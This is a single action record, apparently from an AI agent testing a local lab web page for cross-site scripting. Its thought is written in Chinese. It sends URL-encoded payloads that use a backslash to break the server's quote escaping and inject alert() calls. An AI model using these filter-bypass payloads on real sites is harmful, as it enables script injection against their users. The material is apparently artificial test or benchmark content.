# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 上一轮 " 被服务端转义为 \"，改用反斜杠中和转义并测试存活

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 验证反斜杠是否被过滤及 \\\" 中和转义后的闭合存活; 若反斜杠被拦截改用其他绕过","directly_call_identifier":"backslash_escape_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32881","concurrent":1,"delay-seconds":0,"https":"no","max-body-size":8192,"method":"GET","paths":"/page?name=%5C\n/page?name=%5C%22%3Balert(1)%3B%2F%2F\n/page?name=%5C%22%3Balert(%22%5Cx58%5Cx53%5Cx53%22)%3B%2F%2F","redirect-times":3,"timeout":10},"human_readable_thought":"上一轮 \" 被服务端转义为 \\\"，改用反斜杠中和转义并测试存活","next_movements":[{"content":"无尖括号JS字符串闭合payload测试：用反斜杠中和服务端转义","id":"task_1_3_2","op":"doing"}]}
```

